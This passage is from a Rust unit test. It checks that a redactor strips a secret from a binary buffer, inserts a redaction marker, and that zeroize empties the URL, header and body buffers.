        bin.extend_from_slice(b"\x00tail");
        let (clean_bin, modified) = injected.redactor.redact_bytes(&bin);
        assert!(modified);
        assert!(
            !clean_bin
                .windows(secret.len())
                .any(|w| w == secret.as_bytes())
        );
        assert!(
            clean_bin
                .windows(REDACTED_MARKER.len())
                .any(|w| w == REDACTED_MARKER.as_bytes())
        );

        // Zeroize clears all sensitive buffers in-place
        let mut to_wipe = injected;
        to_wipe.zeroize();
        assert!(to_wipe.url.is_empty());
        assert!(to_wipe.headers.is_empty());
        assert!(to_wipe.body.is_empty());
        Ok(())
    }
}
